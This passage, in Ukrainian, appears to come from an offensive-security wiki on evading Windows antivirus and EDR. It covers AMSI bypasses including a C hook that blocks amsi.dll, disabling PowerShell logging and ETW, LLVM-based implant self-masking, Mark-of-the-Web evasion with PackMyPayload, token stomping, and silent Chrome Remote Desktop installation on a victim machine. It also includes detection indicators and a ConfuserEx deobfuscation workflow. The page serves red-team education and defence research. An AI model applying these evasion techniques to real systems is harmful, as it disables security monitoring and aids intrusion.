Інший обхід, що діє лише в межах процесу, залишає точку входу `AmsiScanBuffer` незмінною. У описаному 64-бітному завантажувачі .NET об’єкт AMSI COM створюється з CLSID `fdb00e52-a214-4aa1-8fba-4357bb0072ec`; `Marshal.GetIUnknownForObject()` повертає вказівник на інтерфейс, а слот його віртуальної таблиці методів зі зміщенням `0x18` використовується як ціль виклику сканування. Завантажувач патчить нативний вказівник для `Console.Clear()` невеликим x64-стабом, змінює цей запис у віртуальній таблиці методів на стаб за допомогою `VirtualProtect()`, а потім відновлює початковий захист сторінки. Для цього потрібні і 64-бітна ширина вказівника, і очікувана структура COM; це не універсальне зміщення для довільних інтерфейсів AMSI чи збірок. Раніше спостережені етапи: [завантаження сайдкара з підписаним AppDomainManager](windows-local-privilege-escalation/dll-hijacking/#signed-appdomainmanager-type-as-a-configuration-file-gadget) та [десеріалізація RESX](../pentesting-web/deserialization/basic-.net-deserialization-objectdataprovider-gadgets-expandedwrapper-and-json.net.md#resx-resource-parsing-to-binaryformatter-and-xaml).<sup>[[51]](#references)</sup>

Спостережувані байти стабу: `41 C7 00 01 00 00 00 33 C0 C3`: вони записують **1** у вказівник результату в `r8` і повертають **0** у `eax`. Отже, у наведеному твердженні, що результат сканування — `AMSI_RESULT_CLEAN` (0), переплутано значення повернення `S_OK` з вихідним переліком. У задокументованому порядку значень `AMSI_RESULT` результату **1** відповідає `AMSI_RESULT_NOT_DETECTED`; він усе ще нижчий за поріг виявлення.<sup>[[51]](#references)[[52]](#references)[[53]](#references)</sup>

### <span class="translation-source-anchor" id="blocking-amsi-by-preventing-amsidll-load-ldrloaddll-hook"></span>Блокування AMSI через запобігання завантаженню amsi.dll (перехоплення LdrLoadDll)

AMSI ініціалізується лише після завантаження `amsi.dll` у поточний процес. Надійний обхід, незалежний від мови програмування, — встановити перехоплення в режимі користувача на `ntdll!LdrLoadDll`, яке повертатиме помилку, якщо запитаний модуль — `amsi.dll`. У результаті AMSI ніколи не завантажується, а сканування в цьому процесі не виконується.<sup>[[23]](#references)</sup>

Загальна схема реалізації (псевдокод x64 C/C++):
```c
#include <windows.h>
#include <winternl.h>

typedef NTSTATUS (NTAPI *pLdrLoadDll)(PWSTR, ULONG, PUNICODE_STRING, PHANDLE);
static pLdrLoadDll realLdrLoadDll;

NTSTATUS NTAPI Hook_LdrLoadDll(PWSTR path, ULONG flags, PUNICODE_STRING module, PHANDLE handle){
    if (module && module->Buffer){
        UNICODE_STRING amsi; RtlInitUnicodeString(&amsi, L"amsi.dll");
        if (RtlEqualUnicodeString(module, &amsi, TRUE)){
            // Pretend the DLL cannot be found → AMSI never initialises in this process
            return STATUS_DLL_NOT_FOUND; // 0xC0000135
        }
    }
    return realLdrLoadDll(path, flags, module, handle);
}

void InstallHook(){
    HMODULE ntdll = GetModuleHandleW(L"ntdll.dll");
    realLdrLoadDll = (pLdrLoadDll)GetProcAddress(ntdll, "LdrLoadDll");
    // Apply inline trampoline or IAT patching to redirect to Hook_LdrLoadDll
    // e.g., Microsoft Detours / MinHook / custom 14‑byte jmp thunk
}
```
Примітки
- Працює однаково з PowerShell, WScript/CScript і спеціальними завантажувачами (з усім, що інакше завантажувало б AMSI).
- Поєднайте це з передаванням скриптів через stdin (`PowerShell.exe -NoProfile -NonInteractive -Command -`), щоб уникнути довгих артефактів командного рядка.
- Цей метод використовують завантажувачі, запущені через LOLBins (наприклад, `regsvr32`, що викликає `DllRegisterServer`).

Інструмент **[https://github.com/Flangvik/AMSI.fail](https://github.com/Flangvik/AMSI.fail)** також генерує скрипти для обходу AMSI.
Інструмент **[https://amsibypass.com/](https://amsibypass.com/)** також генерує скрипти для обходу AMSI, які уникають сигнатурного виявлення завдяки випадково згенерованим користувацьким функціям, змінним і виразам із символами, а також випадковому регістру ключових слів PowerShell.

**Видаліть виявлену сигнатуру**

Ви можете скористатися таким інструментом, як **[https://github.com/cobbr/PSAmsi](https://github.com/cobbr/PSAmsi)** і **[https://github.com/RythmStick/AMSITrigger](https://github.com/RythmStick/AMSITrigger)** , щоб видалити виявлений підпис AMSI з пам’яті поточного процесу. Цей інструмент сканує пам’ять поточного процесу на наявність підпису AMSI, а потім перезаписує його інструкціями NOP, фактично видаляючи його з пам’яті.

**Продукти AV/EDR, що використовують AMSI**

Список продуктів AV/EDR, що використовують AMSI, можна знайти тут: **[https://github.com/subat0mik/whoamsi](https://github.com/subat0mik/whoamsi)**.

**Використання PowerShell версії 2**
Якщо використовувати PowerShell версії 2, AMSI не завантажуватиметься, тож можна запускати скрипти без перевірки AMSI. Ось як це зробити:

```bash
powershell.exe -version 2
```

## <span class="translation-source-anchor" id="ps-logging"></span>Журналювання PS

Журналювання PowerShell — це функція, яка дає змогу записувати всі команди PowerShell, виконані в системі. Вона може бути корисною для аудиту та усунення несправностей, але також може створювати **проблеми для зловмисників, які хочуть уникнути виявлення**.

Щоб обійти журналювання PowerShell, можна скористатися такими методами:

- **Вимкнення транскрибування PowerShell і журналювання модулів**: для цього можна скористатися інструментом [https://github.com/leechristensen/Random/blob/master/CSharp/DisablePSLogging.cs](https://github.com/leechristensen/Random/blob/master/CSharp/DisablePSLogging.cs).
- **Використання PowerShell версії 2**: якщо використовувати PowerShell версії 2, AMSI не завантажуватиметься, тож можна запускати скрипти без перевірки AMSI. Ось як це зробити: `powershell.exe -version 2`
- **Використання некерованого сеансу PowerShell**: скористайтеся [UnmanagedPowerShell](https://github.com/leechristensen/UnmanagedPowerShell), щоб розмістити PowerShell без запуску `powershell.exe` (такий підхід використовує `powerpick` від Cobalt Strike). Це допомагає уникнути засобів контролю, прив’язаних саме до процесу `powershell.exe`, але саме по собі не вимикає AMSI, журналювання блоків скриптів чи інші засоби захисту PowerShell; рівень охоплення залежить від середовища виконання та реалізації хоста.


## <span class="translation-source-anchor" id="obfuscation"></span>Обфускація

> [!TIP]
> У багатьох методах обфускації дані шифруються, що підвищує ентропію бінарного файла й полегшує його виявлення засобами AV та EDR. Будьте обережні й, можливо, застосовуйте шифрування лише до окремих частин коду, які є чутливими або які потрібно приховати.

### <span class="translation-source-anchor" id="deobfuscating-confuserex-protected-net-binaries"></span>Деобфускація .NET-бінарних файлів, захищених ConfuserEx

Під час аналізу шкідливого програмного забезпечення, що використовує ConfuserEx 2 (або комерційні форки), часто доводиться мати справу з кількома рівнями захисту, які блокують декомпілятори та ізольовані середовища.  Наведений нижче робочий процес надійно **відновлює майже оригінальний IL** , який згодом можна декомпілювати в C# за допомогою таких інструментів, як dnSpy або ILSpy.<sup>[[10]](#references)</sup>

1.  Видалення захисту від втручання — ConfuserEx шифрує кожне *тіло методу* й розшифровує його у статичному конструкторі *модуля* (`<Module>.cctor`).  Також змінюється контрольна сума PE-файла, тому будь-яка модифікація призведе до аварійного завершення бінарного файла.  Скористайтеся **AntiTamperKiller** , щоб знайти зашифровані таблиці метаданих, відновити ключі XOR і переписати чисту збірку:
   ```bash
   # https://github.com/wwh1004/AntiTamperKiller
   python AntiTamperKiller.py Confused.exe Confused.clean.exe
   ```
   У вихідних даних містяться 6 параметрів захисту від втручання (`key0-key3`, `nameHash`, `internKey`), які можуть стати в пригоді під час створення власного розпакувальника.

2.  Відновлення символів і потоку керування — передайте *очищений* файл до **de4dot-cex** (форка de4dot із підтримкою ConfuserEx).
   ```bash
   de4dot-cex -p crx Confused.clean.exe -o Confused.de4dot.exe
   ```
   Параметри:
     • `-p crx` — вибрати профіль ConfuserEx 2
     • de4dot скасує сплощення потоку керування, відновить початкові простори імен, класи й імена змінних, а також розшифрує рядкові константи.

3.  Видалення викликів-проксі — ConfuserEx замінює прямі виклики методів легкими обгортками (так званими *викликами-проксі*), щоб ще більше ускладнити декомпіляцію. Видаліть їх за допомогою **ProxyCall-Remover**:
   ```bash
   ProxyCall-Remover.exe Confused.de4dot.exe Confused.fixed.exe
   ```
   Після цього кроку ви маєте побачити звичайні API .NET, як-от `Convert.FromBase64String` або `AES.Create()`, замість непрозорих функцій-обгорток (`Class8.smethod_10`, …).

4.  Ручне очищення — запустіть отриманий бінарний файл у dnSpy та пошукайте великі блоки Base64 або використання `RijndaelManaged`/`TripleDESCryptoServiceProvider`, щоб знайти *справжнє* корисне навантаження. Часто шкідливе ПЗ зберігає його як масив байтів у форматі TLV, ініціалізований усередині `<Module>.byte_0`.

Описаний вище ланцюжок відновлює потік виконання, **не** запускаючи шкідливий зразок — це зручно під час роботи на ізольованій робочій станції.

> 🛈  ConfuserEx створює спеціальний атрибут `ConfusedByAttribute`, який можна використовувати як IOC для автоматичного первинного сортування зразків.

#### <span class="translation-source-anchor" id="one-liner"></span>Однорядкова команда
```bash
autotok.sh Confused.exe  # wrapper that performs the 3 steps above sequentially
```

---

- [**InvisibilityCloak**](https://github.com/h4wkst3r/InvisibilityCloak)**: обфускатор C#**
- [**Obfuscator-LLVM**](https://github.com/obfuscator-llvm/obfuscator): Мета цього проєкту — надати форк набору інструментів компіляції [LLVM](http://www.llvm.org/) з відкритим вихідним кодом, який підвищує безпеку програмного забезпечення завдяки [обфускації коду](<http://en.wikipedia.org/wiki/Obfuscation_(software)>) та захисту від підроблення.
- [**ADVobfuscator**](https://github.com/andrivet/ADVobfuscator): ADVobfuscator демонструє, як за допомогою мови `C++11/14` генерувати обфускований код під час компіляції без зовнішніх інструментів і без модифікації компілятора.
- [**obfy**](https://github.com/fritzone/obfy): Додає рівень обфускованих операцій, згенерованих засобами метапрограмування шаблонів C++, що трохи ускладнить життя тому, хто захоче зламати застосунок.
- [**Alcatraz**](https://github.com/weak1337/Alcatraz): Alcatraz — це обфускатор бінарних файлів x64, який може обфускувати різні PE-файли, зокрема .exe, .dll, .sys
- [**metame**](https://github.com/a0rtega/metame): Metame — це простий рушій метаморфного коду для довільних виконуваних файлів.
- [**ropfuscator**](https://github.com/ropfuscator/ropfuscator): ROPfuscator — це платформа для детальної обфускації коду мов, що підтримуються LLVM, із використанням ROP (програмування, орієнтованого на повернення). ROPfuscator обфускує програму на рівні асемблерного коду, перетворюючи звичайні інструкції на ланцюжки ROP і руйнуючи наше звичне уявлення про нормальний потік керування.
- [**Nimcrypt**](https://github.com/icyguider/nimcrypt): Nimcrypt — це криптер PE-файлів .NET, написаний мовою Nim.
- [**inceptor**](https://github.com/klezVirus/inceptor): Inceptor може перетворювати наявні EXE/DLL на шеллкод, а потім завантажувати їх

### <span class="translation-source-anchor" id="llvm-compiler-assisted-per-function-self-masking"></span>Самомаскування окремих функцій за допомогою компілятора LLVM

Замість того, щоб маскувати весь імплант лише на час сну, модифікований бекенд LLVM X86 може залишати вибрані функції замаскованими за допомогою XOR, коли вони неактивні. PoC Function Peekaboo вибирає демангльовані назви, що містять `REG_`, вставляє позиційно-незалежні заглушки входу/виходу навколо остаточного машинного коду та створює один спільний обробник маскування в `.text`; сигнатури на рівні вихідного коду та домовленість про виклики Windows x64 залишаються незмінними.<sup>[[38]](#references)[[39]](#references)</sup>

#### <span class="translation-source-anchor" id="backend-control-flow-transformation"></span>Перетворення потоку керування в бекенді

Це слід робити після вибору інструкцій та оптимізації, оскільки перетворення має охоплювати **кожну згенеровану інструкцію повернення** й знати точне компонування x86. Перед генерацією коду `MachineFunctionPass` знаходить останній `MachineInstr::isReturn()` і видаляє його, щоб останній шлях переходив до доданого епілогу, а попередні інструкції повернення замінює на `JMP_1 handler`. Залишайте згенероване компілятором розбирання стека/кадру перед кожною інструкцією повернення; перенаправляйте лише саму інструкцію повернення.<sup>[[38]](#references)[[39]](#references)</sup>

`X86AsmPrinter::emitFunctionBodyStart()` і `emitFunctionBodyEnd()` генерують заглушки для кожної функції, тоді як `emitEndOfAsmFile()` генерує обробник. Символи, спільні для етапів генерування, дають змогу переходу в прологу спрямовуватися до подальшого епілогу; для вручну згенерованої близької інструкції `je` запишіть `0F 84`, а за ним — чотирибайтовий вираз MC `target - address_after_je`. Виклики й переходи до обробника натомість можна згенерувати як об’єкти `MCInst` (`CALL64pcrel32` і `JMP_1`). Якщо для невибраної функції нічого не змінено, прохід має повертати `false`; у PoC помилково повертається `true` на цьому шляху.<sup>[[38]](#references)[[39]](#references)</sup>

#### <span class="translation-source-anchor" id="metadata-and-pre-crt-initialization"></span>Метадані та ініціалізація до CRT

У PoC ключ XOR і записи по 16 байтів, що містять вказівник на функцію з релокацією завантажувачем і довжину під час виконання, розміщено в `.funcmeta`. Хоча поле C має тип `uint32_t`, обробник читає QWORD за зміщенням `+8` у записі, захоплюючи довжину та її вирівнювальні байти, і переходить до наступного запису на `0x10`. Назви секцій PE займають лише вісім байтів, тому під час пошуку в рантаймі виявляється `.funcmet`. Зовнішній патчер додає виконувану секцію `.stub`, зберігає в ній старий RVA точки входу й перенаправляє `AddressOfEntryPoint`; PIC-заглушка отримує базу образу з `gs:[0x60]` → `[PEB+0x10]`, обходить імпорти PE32+, щоб знайти вже імпортовану функцію `VirtualProtect`, і виконується до CRT.<sup>[[38]](#references)[[39]](#references)</sup>

Під час ініціалізації в `gs:[0xE8]` встановлюється маркер, а потім викликається кожна функція з метаданих. Її постійно доступний для читання пролог записує початок функції в `gs:[0xF0]`, виявляє маркер і пропускає ще не розшифроване тіло. Потім епілог виконує `call handler`; після того як обробник зберігає 13 регістрів ( `0x68` байтів), адреса повернення за адресою `[rsp+0x68]` є кінцем перетвореної функції, тож значення `end - start` можна записати в її запис метаданих. Після маскування всіх тіл заглушка скидає маркер і переходить до `ImageBase + original_entry_point_RVA`.<sup>[[38]](#references)[[39]](#references)</sup>

Під час звичайного виклику пролог викликає той самий симетричний обробник для декодування тіла. Фінальний шлях переходить у дописаний епілог, тоді як кожне попереднє повернення переходить безпосередньо до спільного обробника. У звичайному епілозі також використовується `jmp handler`, а не `call`, тож після повторного маскування інструкція `ret` обробника використовує адресу повернення початкового викликувача й зберігає результат функції в `RAX`.<sup>[[38]](#references)[[39]](#references)</sup>

#### <span class="translation-source-anchor" id="masking-primitive-and-analysis-indicators"></span>Примітив маскування та індикатори аналізу

Обробник знаходить поточний запис, пропускає фіксований видимий пролог (у цій збірці — `0x46` байтів), змінює права доступу до решти на `PAGE_EXECUTE_READWRITE`, застосовує XOR побайтно з молодшим байтом ключа, а потім встановлює права `PAGE_EXECUTE_READ`. Отже, той самий цикл декодує тіло під час входу й кодує його під час кожного звичайного виходу.<sup>[[38]](#references)[[39]](#references)</sup>

До характерних індикаторів цієї конструкції належать:<sup>[[38]](#references)[[39]](#references)</sup>

- точка входу всередині виконуваної секції `.stub` і секція `.funcmet` із ключем та релокованими вказівниками на `.text`;
- розбір PEB, таблиці імпортів і таблиці секцій до CRT, після чого виконуються виклики через кожен вказівник із метаданих;
- однакові PIC-прологи з `call`/`pop` і численні точки повернення, перенаправлені до одного обробника;
- записує в `gs:[0xE8]`, `gs:[0xF0]` і `gs:[0xF8]`, після чого багаторазово змінює захист за допомогою `VirtualProtect` і виконує побайтові XOR-записи в виконувані сторінки, відображені з образу.

Це ухилення від сканерів пам’яті, а не криптографічний захист: пропатчений файл усе ще містить оригінальний відкритий код, а налагоджувач може зупинитися на `VirtualProtect` або циклі XOR і зняти дамп активної функції. Однобайтовий XOR, читабельні метадані та фіксована межа `0x46` також спрощують відновлення офлайн.<sup>[[38]](#references)[[39]](#references)</sup>

> [!WARNING]
> Слоти TEB у PoC є локальними для потоку, але змінені сторінки коду є спільними для всього процесу. Тому паралельний або рекурсивний вхід може перемикати інструкції, поки виконується інший виклик; винятки й нелокальні виходи також можуть обійти повторне маскування. Надійна реалізація має синхронізувати перемикання, відновлювати захист, фактично повернений через `lpflOldProtect`, уникати жорстко заданої довжини заглушки, перевіряти шляхи і `call`, і `jmp` на дотримання вирівнювання стека x64 та викликати `FlushInstructionCache` після перезапису виконуваних байтів. Microsoft прямо покладає на викликача відповідальність за узгодженість кешу інструкцій під час зміни виконуваного коду.<sup>[[38]](#references)[[39]](#references)[[40]](#references)</sup>

## <span class="translation-source-anchor" id="smartscreen--motw"></span>SmartScreen і MoTW

Можливо, ви бачили цей екран під час завантаження деяких виконуваних файлів з інтернету та їх запуску.

Microsoft Defender SmartScreen — це механізм безпеки, покликаний захистити кінцевого користувача від запуску потенційно шкідливих програм.

<figure><img src="../images/image (664).png" alt=""><figcaption></figcaption></figure>

SmartScreen переважно працює на основі репутації: програми, які завантажують нечасто, викликають SmartScreen, який попереджає кінцевого користувача й не дає йому запустити файл (хоча його все одно можна запустити, натиснувши «Докладніше» -> «Усе одно запустити»).

**MoTW** (Mark of The Web, «мітка вебу») — це [альтернативний потік даних NTFS](<https://en.wikipedia.org/wiki/NTFS#Alternate_data_stream_(ADS)>) із назвою Zone.Identifier, який автоматично створюється під час завантаження файлів з інтернету та містить URL-адресу, звідки файл було завантажено.

<figure><img src="../images/image (237).png" alt=""><figcaption><p>Перевірка ADS Zone.Identifier для файлу, завантаженого з інтернету.</p></figcaption></figure>

> [!TIP]
> Важливо зазначити, що виконувані файли, підписані **довіреним** сертифікатом підпису, **не викликатимуть SmartScreen**.

Дуже дієвий спосіб запобігти отриманню вашими корисними навантаженнями «мітки вебу» — запакувати їх у контейнер, наприклад ISO-образ. Це працює тому, що Mark-of-the-Web (MOTW) **не можна** застосувати до томів, відформатованих не в **NTFS** .

<figure><img src="../images/image (640).png" alt=""><figcaption></figcaption></figure>

[**PackMyPayload**](https://github.com/mgeeky/PackMyPayload/) — це інструмент, який пакує корисні навантаження в контейнери, щоб уникнути «мітки вебу».

Приклад використання:

```bash
PS C:\Tools\PackMyPayload> python .\PackMyPayload.py .\TotallyLegitApp.exe container.iso

+      o     +              o   +      o     +              o
    +             o     +           +             o     +         +
    o  +           +        +           o  +           +          o
-_-^-^-^-^-^-^-^-^-^-^-^-^-^-^-^-^-_-_-_-_-_-_-_,------,      o
   :: PACK MY PAYLOAD (1.1.0)       -_-_-_-_-_-_-|   /\_/\
   for all your container cravings   -_-_-_-_-_-~|__( ^ .^)  +    +
-_-_-_-_-_-_-_-_-_-_-_-_-_-_-_-_-__-_-_-_-_-_-_-''  ''
+      o         o   +       o       +      o         o   +       o
+      o            +      o    ~   Mariusz Banach / mgeeky    o
o      ~     +           ~          <mb [at] binary-offensive.com>
    o           +                         o           +           +

[.] Packaging input file to output .iso (iso)...
Burning file onto ISO:
    Adding file: /TotallyLegitApp.exe

[+] Generated file written to (size: 3420160): container.iso
```

Ось демонстрація обходу SmartScreen шляхом пакування корисних навантажень в ISO-файли за допомогою [PackMyPayload](https://github.com/mgeeky/PackMyPayload/)

<figure><img src="../images/packmypayload_demo.gif" alt=""><figcaption></figcaption></figure>

## ETW

Event Tracing for Windows (ETW) — це потужний механізм журналювання у Windows, який дає змогу програмам і системним компонентам **реєструвати події**. Однак його також можуть використовувати засоби безпеки для моніторингу та виявлення зловмисної активності.

Подібно до вимкнення (обходу) AMSI, можна змусити функцію **`EtwEventWrite`** процесу в просторі користувача негайно повертати керування, не реєструючи жодних подій. Для цього функцію патчать у пам’яті, щоб вона негайно повертала керування, фактично вимикаючи журналювання ETW для цього процесу.

Більше інформації можна знайти в **[https://blog.xpnsec.com/hiding-your-dotnet-etw/](https://blog.xpnsec.com/hiding-your-dotnet-etw/) і [https://github.com/repnz/etw-providers-docs/](https://github.com/repnz/etw-providers-docs/)**.<sup>[[33]](#references)[[34]](#references)</sup>


## <span class="translation-source-anchor" id="c-assembly-reflection"></span>Рефлексія збірок C#

Завантаження бінарних файлів C# у пам’ять відоме вже досить давно й досі залишається чудовим способом запускати інструменти післяексплуатаційного етапу, не потрапляючи на очі антивірусним засобам.

Оскільки корисне навантаження завантажується безпосередньо в пам’ять, не торкаючись диска, нам потрібно буде подбати лише про патчинг AMSI для всього процесу.

Більшість фреймворків C2 (sliver, Covenant, metasploit, CobaltStrike, Havoc тощо) уже дають змогу виконувати збірки C# безпосередньо в пам’яті, але є різні способи це зробити:

- **Форкнути\&запустити**

Цей метод передбачає **створення нового витратного процесу**, ін’єктування в нього шкідливого коду постексплуатації, виконання цього коду й завершення нового процесу після закінчення. У цього методу є переваги й недоліки. Його перевага полягає в тому, що виконання відбувається **поза** процесом нашого імпланта Beacon. Це означає, що якщо під час наших дій постексплуатації щось піде не так або нас викриють, **імплант має значно більше шансів** **вижити.** Недолік полягає в **більшій імовірності** бути виявленими **поведінковими засобами виявлення**.

<figure><img src="../images/image (215).png" alt=""><figcaption></figcaption></figure>

- **Вбудований**

Йдеться про ін’єктування шкідливого коду постексплуатації **у власний процес**. Так можна уникнути створення нового процесу й перевірки його антивірусом, але недолік полягає в тому, що якщо під час виконання корисного навантаження щось піде не так, **імовірність** **втратити маяк** буде значно вищою, оскільки він може аварійно завершитися.

<figure><img src="../images/image (1136).png" alt=""><figcaption></figcaption></figure>

> [!TIP]
> Щоб дізнатися більше про завантаження збірок C#, перегляньте цю статтю [https://securityintelligence.com/posts/net-execution-inlineexecute-assembly/](https://securityintelligence.com/posts/net-execution-inlineexecute-assembly/) а також їхній BOF InlineExecute-Assembly ([https://github.com/xforcered/InlineExecute-Assembly](https://github.com/xforcered/InlineExecute-Assembly))

Також можна завантажувати збірки C# **із PowerShell**; див. [Invoke-SharpLoader](https://github.com/S3cur3Th1sSh1t/Invoke-SharpLoader) і [відео від S3cur3th1sSh1t](https://www.youtube.com/watch?v=oe11Q-3Akuk).

## <span class="translation-source-anchor" id="nativeaot-webassembly-repackaging-of-net-tools-wasmforge"></span>Перепакування інструментів .NET у WebAssembly за допомогою NativeAOT (WasmForge)

Звичайні методи `execute-assembly` зберігають розпізнаваний MSIL і зрештою ініціалізують CLR. **WasmForge** натомість змінює середовище виконання: переносить проєкт C# на експериментальну ціль NativeAOT-LLVM WASI, компілює його заздалегідь у WebAssembly і вбудовує цей модуль у Windows PE-хост на основі Wazero. Отриманому процесу не потрібні CLR, JIT або хост `dotnet` цільової системи, тому правила, що спираються лише на назви керованих збірок, завантаження CLR, AMSI або .NET ETW, втрачають пряму видимість. Це техніка обходу виявлення й пакування, а не обходу межі привілеїв: гостьова програма зберігає дозволи початкового інструмента й спостережувану поведінку ОС.<sup>[[44]](#references)[[45]](#references)</sup>

### <span class="translation-source-anchor" id="building-a-c-project"></span>Збирання проєкту C#

Рекомендований спосіб збирання — Docker-середовище проєкту, що містить .NET 10 SDK, робоче навантаження NativeAOT-LLVM, WASI SDK 24.0, компонувальник і залежності для підписування. Файл `.csproj` виявляється автоматично; одноетапне збирання виконує перенесення, виправлення сумісності, компіляцію WASM, створення PE та підписування.<sup>[[45]](#references)</sup>

```bash
# From the WasmForge repository
make docker-build
make docker-run DOCKER_SRC=/path/to/Seatbelt DOCKER_PROJECT=seatbelt

# Equivalent direct build when all prerequisites are installed
GOOS=windows GOARCH=amd64 ./wasmforge build --win32-apis \
  -o seatbelt.exe /path/to/Seatbelt/Seatbelt/
```

Для усунення несправностей або перевірки згенерованого коду розбийте процес на етапи `wasmforge dotnet-migrate <dir>`, `wasmforge dotnet-patch <dir>`, `dotnet publish -c Release -r wasi-wasm` і завершальний `wasmforge build --wasm <module> --nativeaot --win32-apis -o <output.exe>`. У середовищі збирання також використовується обгортка `wasm-component-ld`, щоб уникнути кодування компонентів WASI Preview 2 і створити звичайний модуль, очікуваний вбудованим середовищем виконання.<sup>[[44]](#references)[[45]](#references)</sup>

### <span class="translation-source-anchor" id="bridging-wasm32-c-to-x64-win32"></span>Міст між wasm32 C# і x64 Win32

Це не прозора повторна компіляція. У NativeAOT-WASI відсутні або змінені можливості BCL, орієнтовані на Windows, а гостьова програма wasm32 зазвичай виділяє чотирибайтові слоти для вказівників, тоді як x64 API можуть повертати восьмибайтові вказівники. WasmForge розв’язує обидві проблеми за допомогою таких згенерованих рівнів:<sup>[[44]](#references)</sup>

1. Патчер вихідного коду усуває семантичні відмінності, специфічні для AOT, і перенаправляє непідтримувані виклики до реєстру, каналів, WMI, механізмів ідентифікації, служб каталогів, версій файлів, LSA та подібних компонентів до помічників `Wf*`.
2. Сканер P/Invoke створює зіставлення `DirectPInvoke` для NativeAOT, щоб виклики `[DllImport]` прив’язувалися до скомпонованих символів мосту C, а не завантажували динамічно оголошену DLL усередині гостьового середовища.
3. Вказівники, прив’язані до хоста, використовують `ulong` у C# і `uint64_t` у C. Універсальний диспетчер передає виклик обробнику Win32 на хості; `out8_mask` позначає справжні восьмибайтові вихідні слоти, старші половини яких потрібно зберегти. Для вихідних даних у форматі wasm32 без таких позначок використовується захист зі знімком і відновленням, щоб запис x64 не пошкодив сусідні чотири байти.
4. Спеціалізовані мости хоста обробляють операції, які не вписуються в універсальну диспетчеризацію системних викликів, як-от доступ до кешу квитків LSA, операції Kerberos/BCrypt зі структурованими результатами, трафік TCP до KDC і запити LDAP.

Наприклад, обгортка для `version.dll!VerQueryValueW` передає чотири адреси хоста й установлює біти 2 і 3 (`0xC`), оскільки вказівник на значення та довжина є восьмибайтовими вихідними слотами. Сама обгортка залишається універсальною та передає назву DLL, назву експорту, аргументи й маску до `wf_call_v2`; хост виконує перетворення вказівників і викликає нативний API.<sup>[[44]](#references)</sup>

```c
uint32_t version_VerQueryValueW_v2(uint64_t block, uint64_t subblock,
    uint64_t value_out, uint64_t length_out) {
    return (uint32_t)wf_call_v2("version.dll", "VerQueryValueW", 4,
        0xC, block, subblock, value_out, length_out);
}
```

### <span class="translation-source-anchor" id="limitations-and-detection-pivots"></span>Обмеження та напрями виявлення

Код із інтенсивним використанням рефлексії, динамічне завантаження збірок, довільні нативні зворотні виклики та складні структури x64, що повертаються в пам’ять WASM, усе ще можуть потребувати окремих патчів для кожного інструмента або взагалі не працювати. Універсальні сокети WASI Preview 2 також можуть потрапляти до порожніх заглушок, тому підтримувані інструменти використовують програмні прокладки хоста для конкретних протоколів. Перевіряйте кожну команду на нативній збірці, а не припускайте, що функціональність повністю збігається.<sup>[[44]](#references)[[45]](#references)</sup>

Ця методика змінює телеметрію, а не робить корисне навантаження невидимим. Виявлення можна зосередити на PE-файлі, що містить або матеріалізує модуль WASM, поведінці середовища виконання на кшталт Wazero, незвичному виділенні й копіюванні пам’яті між хостом і гостьовим середовищем, універсальній прямій диспетчеризації Win32, аномаліях підпису й ресурсів PE, а також на подальших викликах API та мережевому трафіку. Тому відсутність подій завантаження CLR, AMSI або ETW для .NET не слід вважати доказом нешкідливості процесу.<sup>[[44]](#references)</sup>

## <span class="translation-source-anchor" id="using-other-programming-languages"></span>Використання інших мов програмування

Як запропоновано в [**https://github.com/deeexcee-io/LOI-Bins**](https://github.com/deeexcee-io/LOI-Bins), шкідливий код можна виконувати й іншими мовами, надавши скомпрометованій машині доступ **до середовища інтерпретатора, установленого на SMB-ресурсі під контролем зловмисника**.

Надавши доступ до бінарних файлів інтерпретатора та середовища на SMB-ресурсі, ви зможете **виконувати довільний код цими мовами в пам’яті** скомпрометованої машини.

У репозиторії зазначено: Defender і далі сканує скрипти, але використання Go, Java, PHP тощо дає нам **більше можливостей обходити статичні сигнатури**. Тестування випадкових не обфускованих скриптів зворотної оболонки цими мовами виявилося успішним.

## <span class="translation-source-anchor" id="webassembly-re-hosting-for-static-analysis-evasion"></span>Повторне розміщення WebAssembly для обходу статичного аналізу

<a id="bridging-linear-memory-to-native-apis"></a>
<a id="per-build-wasm-vm-polymorphism"></a>
<a id="camouflaging-the-outer-go-executable"></a>

{{#ref}}
virtualized-payload-execution.md#webassembly-re-hosting-for-static-analysis-evasion
{{#endref}}

## <span class="translation-source-anchor" id="tokenstomping"></span>Підміна токена

Підміна токена змінює маркер доступу засобу захисту, наприклад EDR або антивірусу. Зниження привілеїв токена може залишити процес запущеним, водночас не даючи йому виконувати привілейовані дії з перевірки чи усунення загроз.

Щоб запобігти цьому, Windows могла б **не дозволяти зовнішнім процесам** отримувати дескриптори токенів процесів безпеки.

- [**https://github.com/pwn1sher/KillDefender/**](https://github.com/pwn1sher/KillDefender/)
- [**https://github.com/MartinIngesen/TokenStomp**](https://github.com/MartinIngesen/TokenStomp)
- [**https://github.com/nick-frischkorn/TokenStripBOF**](https://github.com/nick-frischkorn/TokenStripBOF)

## <span class="translation-source-anchor" id="using-trusted-software"></span>Використання довіреного програмного забезпечення

### <span class="translation-source-anchor" id="chrome-remote-desktop"></span>Віддалений робочий стіл Chrome

Як описано в [**цій публікації в блозі**](https://trustedsec.com/blog/abusing-chrome-remote-desktop-on-red-team-operations-a-practical-guide), Chrome Remote Desktop легко просто розгорнути на ПК жертви, а потім скористатися ним, щоб захопити контроль і закріпитися в системі:<sup>[[35]](#references)</sup>
1. Завантажте з https://remotedesktop.google.com/, натисніть «Set up via SSH», а потім клацніть файл MSI для Windows, щоб завантажити його.
2. Запустіть інсталятор у фоновому режимі на комп’ютері жертви (потрібні права адміністратора): `msiexec /i chromeremotedesktophost.msi /qn`
3. Поверніться на сторінку Chrome Remote Desktop і натисніть «Далі». Майстер попросить вас авторизуватися; натисніть кнопку «Authorize», щоб продовжити.
4. Виконайте надану команду, внісши необхідні зміни: `"%PROGRAMFILES(X86)%\Google\Chrome Remote Desktop\CurrentVersion\remoting_start_host.exe" --code="YOUR_UNIQUE_CODE" --redirect-url="https://remotedesktop.google.com/_/oauthredirect" --name=%COMPUTERNAME% --pin=111111` (параметр `--pin` задає PIN-код без використання графічного інтерфейсу).
 

## <span class="translation-source-anchor" id="advanced-evasion"></span>Просунуті методи ухилення

{{#ref}}
virtualized-payload-execution.md
{{#endref}}

Ухилення — дуже складна тема: іноді потрібно враховувати багато різних джерел телеметрії в одній системі, тож у зрілих середовищах залишатися цілком непомітним практично неможливо.

У кожного середовища, з яким ви працюватимете, є свої сильні та слабкі сторони.

Наполегливо раджу подивитися цю доповідь від [@ATTL4S](https://twitter.com/DaniLJ94), щоб ознайомитися з просунутішими методами ухилення.


{{#ref}}
https://vimeo.com/502507556?embedded=true&owner=32913914&source=vimeo_logo
{{#endref}}

